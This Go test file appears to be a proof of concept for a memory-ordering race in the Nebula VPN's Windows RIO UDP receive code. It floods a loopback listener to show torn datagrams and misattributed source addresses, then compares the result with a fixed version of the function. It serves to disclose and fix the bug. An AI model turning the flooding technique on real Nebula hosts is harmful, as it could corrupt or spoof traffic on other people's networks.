//go:build windows && !e2e_testing

// Genuine-Windows PoC for SOR-NTHRJD: drives the REAL RIOConn.receive()
// (udp_rio_windows.go) from slackhq/nebula@12d7350d654b578b433f5f7b29ec52b242da9068
// against real Winsock RIO on loopback UDP, with a patterned legitimate
// sender and a patterned flooding sender. A received (addr,data,len) triple
// is TORN if it is not exactly one self-consistent datagram from the sender
// its source address claims. receiveFixed() is the same code with the copy
// moved before Return(1)/insertReceiveRequest() (the suggested fix).
package udp

import (
	"errors"
	"fmt"
	"hash/crc32"
	"io"
	"log/slog"
	"net"
	"net/netip"
	"os"
	"runtime"
	"strconv"
	"sync"
	"testing"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
	"golang.zx2c4.com/wireguard/conn/winrio"
)

func makePayload(kind byte, seq uint32, length int) []byte {
	b := make([]byte, length)
	b[0] = kind
	fill := byte(0x41)
	if kind == 'F' {
		fill = 0xAA
	}
	for i := 1; i < length-4; i++ {
		b[i] = fill
	}
	b[1] = byte(seq)
	b[2] = byte(seq >> 8)
	b[3] = byte(seq >> 16)
	b[4] = byte(seq >> 24)
	crc := crc32.ChecksumIEEE(b[:length-4])
	b[length-4] = byte(crc)
	b[length-3] = byte(crc >> 8)
	b[length-2] = byte(crc >> 16)
	b[length-1] = byte(crc >> 24)
	return b
}

// dataConsistent reports the sender the payload itself claims (by pattern)
// and whether the payload is one intact datagram from that sender.
func dataConsistent(n int, legitPort, floodPort uint16, buf []byte) (uint16, bool) {
	if n < 16 {
		return 0, false
	}
	var wantPort uint16
	var fill byte
	switch buf[0] {
	case 'L':
		wantPort, fill = legitPort, 0x41
	case 'F':
		wantPort, fill = floodPort, 0xAA
	default:
		return 0, false
	}
	for i := 5; i < n-4; i++ {
		if buf[i] != fill {
			return wantPort, false // bytes from two datagrams
		}
	}
	crc := crc32.ChecksumIEEE(buf[:n-4])
	stored := uint32(buf[n-4]) | uint32(buf[n-3])<<8 | uint32(buf[n-2])<<16 | uint32(buf[n-1])<<24
	return wantPort, crc == stored
}

// consistent: could (n, epPort, buf) be one untorn datagram from epPort?
func consistent(n int, epPort uint16, legitPort, floodPort uint16, buf []byte) bool {
	sender, dataOK := dataConsistent(n, legitPort, floodPort, buf)
	return dataOK && epPort == sender
}

func epPortOf(rua windows.RawSockaddrInet6) uint16 {
	return (rua.Port >> 8) | ((rua.Port & 0xff) << 8)
}

// receiveFixed mirrors RIOConn.receive with the packet copied out BEFORE
// u.rx.Return(1) / u.insertReceiveRequest() repost the slot to the kernel.
func (u *RIOConn) receiveFixed(buf []byte) (int, windows.RawSockaddrInet6, error) {
	if !u.isOpen.Load() {
		return 0, windows.RawSockaddrInet6{}, net.ErrClosed
	}
	u.rx.mu.Lock()
	defer u.rx.mu.Unlock()
	var results [1]winrio.Result
	for {
		count := uint32(0)
		for tries := 0; count == 0 && tries < receiveSpins; tries++ {
			if tries > 0 {
				if !u.isOpen.Load() {
					return 0, windows.RawSockaddrInet6{}, net.ErrClosed
				}
				procyield(1)
			}
			count = winrio.DequeueCompletion(u.rx.cq, results[:])
		}
		if count == 0 {
			if err := winrio.Notify(u.rx.cq); err != nil {
				return 0, windows.RawSockaddrInet6{}, err
			}
			var bytes uint32
			var key uintptr
			var overlapped *windows.Overlapped
			if err := windows.GetQueuedCompletionStatus(u.rx.iocp, &bytes, &key, &overlapped, windows.INFINITE); err != nil {
				return 0, windows.RawSockaddrInet6{}, err
			}
			if !u.isOpen.Load() {
				return 0, windows.RawSockaddrInet6{}, net.ErrClosed
			}
			count = winrio.DequeueCompletion(u.rx.cq, results[:])
			if count == 0 {
				return 0, windows.RawSockaddrInet6{}, io.ErrNoProgress
			}
		}
		isEMSGSIZE := windows.Errno(results[0].Status) == windows.WSAEMSGSIZE
		var n int
		var ep windows.RawSockaddrInet6
		if results[0].Status == 0 {
			packet := (*ringPacket)(unsafe.Pointer(uintptr(results[0].RequestContext)))
			ep = packet.addr
			n = copy(buf, packet.data[:results[0].BytesTransferred])
		}
		u.rx.Return(1)
		if err := u.insertReceiveRequest(); err != nil {
			return 0, windows.RawSockaddrInet6{}, err
		}
		if isEMSGSIZE {
			continue
		}
		if results[0].Status != 0 {
			return 0, windows.RawSockaddrInet6{}, windows.Errno(results[0].Status)
		}
		return n, ep, nil
	}
}

type armStats struct {
	arm        string
	fixed      bool
	flood      bool
	total      int
	legitOK    int
	floodOK    int
	torn       int
	tornDataOKAddrBad int // payload intact, source addr from other sender (roaming-shaped)
	tornDataBadAddrOK int // payload torn, addr matches payload head sender
	tornBothBad       int
	recvErrors int
	examples   []string
}

func runArm(t *testing.T, name string, fixed, flood bool, dur, prefill, recvDelay time.Duration) armStats {
	t.Helper()
	stats := armStats{arm: name, fixed: fixed, flood: flood}
	l := slog.New(slog.DiscardHandler)
	u, err := NewRIOListener(l, netip.MustParseAddr("127.0.0.1"), 0)
	if err != nil {
		t.Fatalf("arm %s: NewRIOListener: %v", name, err)
	}
	defer u.Close()
	la, err := u.LocalAddr()
	if err != nil {
		t.Fatalf("arm %s: LocalAddr: %v", name, err)
	}
	dest := &net.UDPAddr{IP: net.ParseIP("127.0.0.1"), Port: int(la.Port())}
	legitConn, err := net.DialUDP("udp4", nil, dest)
	if err != nil {
		t.Fatalf("arm %s: dial legit: %v", name, err)
	}
	defer legitConn.Close()
	legitPort := uint16(legitConn.LocalAddr().(*net.UDPAddr).Port)
	var floodConn *net.UDPConn
	var floodPort uint16
	if flood {
		floodConn, err = net.DialUDP("udp4", nil, dest)
		if err != nil {
			t.Fatalf("arm %s: dial flood: %v", name, err)
		}
		defer floodConn.Close()
		floodPort = uint16(floodConn.LocalAddr().(*net.UDPAddr).Port)
	}
	stop := make(chan struct{})
	var wg sync.WaitGroup
	send := func(conn *net.UDPConn, kind byte, length int, pace time.Duration) {
		defer wg.Done()
		var seq uint32
		payload := make([]byte, length)
		for {
			select {
			case <-stop:
				return
			default:
			}
			copy(payload, makePayload(kind, seq, length))
			_, _ = conn.Write(payload)
			seq++
			if pace > 0 {
				time.Sleep(pace)
			}
		}
	}
	wg.Add(1)
	if flood {
		go send(legitConn, 'L', 512, 0)
	} else {
		go send(legitConn, 'L', 512, 200*time.Microsecond)
	}
	if flood {
		wg.Add(1)
		go send(floodConn, 'F', 256, 0)
	}
	if prefill > 0 {
		// Let flood completions accumulate in the CQ (pending drains toward 0)
		// before the receiver starts, as happens when downstream Nebula
		// processing (decrypt/firewall/TUN write) lags the kernel.
		time.Sleep(prefill)
	}
	buf := make([]byte, MTU)
	deadline := time.Now().Add(dur)
	for time.Now().Before(deadline) {
		var n int
		var rua windows.RawSockaddrInet6
		var rerr error
		if fixed {
			n, rua, rerr = u.receiveFixed(buf)
		} else {
			n, rua, rerr = u.receive(buf)
		}
		if rerr != nil {
			if errors.Is(rerr, net.ErrClosed) {
				break
			}
			stats.recvErrors++
			continue
		}
		stats.total++
		if recvDelay > 0 {
			// Simulate downstream per-packet processing between receive() calls.
			end := time.Now().Add(recvDelay)
			for time.Now().Before(end) {
				runtime.Gosched()
			}
		}
		ep := epPortOf(rua)
		if consistent(n, ep, legitPort, floodPort, buf) {
			if ep == legitPort {
				stats.legitOK++
			} else {
				stats.floodOK++
			}
		} else {
			stats.torn++
			sender, dataOK := dataConsistent(n, legitPort, floodPort, buf)
			switch {
			case dataOK && ep != sender:
				stats.tornDataOKAddrBad++
			case !dataOK && ep == sender:
				stats.tornDataBadAddrOK++
			default:
				stats.tornBothBad++
			}
			if len(stats.examples) < 8 && n >= 16 {
				stats.examples = append(stats.examples, fmt.Sprintf("n=%d epPort=%d payloadSender=%d dataOK=%v head=%q", n, ep, sender, dataOK, buf[:8]))
			}
		}
	}
	close(stop)
	wg.Wait()
	rate := 0.0
	if stats.total > 0 {
		rate = 100 * float64(stats.torn) / float64(stats.total)
	}
	fmt.Printf("RESULT arm=%s fixed=%v flood=%v dur=%s prefill=%s recvDelay=%s total=%d legitOK=%d floodOK=%d torn=%d tornPct=%.4f tornDataOKAddrBad=%d tornDataBadAddrOK=%d tornBothBad=%d recvErr=%d legitPort=%d floodPort=%d examples=%q\n",
		name, fixed, flood, dur, prefill, recvDelay, stats.total, stats.legitOK, stats.floodOK, stats.torn, rate, stats.tornDataOKAddrBad, stats.tornDataBadAddrOK, stats.tornBothBad, stats.recvErrors, legitPort, floodPort, stats.examples)
	return stats
}

func TestRIOTear(t *testing.T) {
	secs := 8
	if v := os.Getenv("RIOTEAR_SECONDS"); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			secs = n
		}
	}
	fmt.Printf("RIOTEAR START secondsPerFloodArm=%d\n", secs)
	neg := runArm(t, "neg-control-noflood-vuln-order", false, false, 3*time.Second, 0, 0)
	exp := runArm(t, "exploit-flood-vuln-order", false, true, time.Duration(secs)*time.Second, 0, 0)
	slow := runArm(t, "exploit-flood-slowrecv-vuln-order", false, true, 20*time.Second, 1*time.Second, 20*time.Microsecond)
	fix := runArm(t, "fixed-order-flood-slowrecv", true, true, 20*time.Second, 1*time.Second, 20*time.Microsecond)
	fmt.Printf("RIOTEAR SUMMARY negTorn=%d/%d exploitTorn=%d/%d slowTorn=%d/%d fixedTorn=%d/%d\n",
		neg.torn, neg.total, exp.torn, exp.total, slow.torn, slow.total, fix.torn, fix.total)
	if exp.total == 0 {
		t.Fatalf("exploit arm received nothing (RIO listener not functional on this host?)")
	}
}
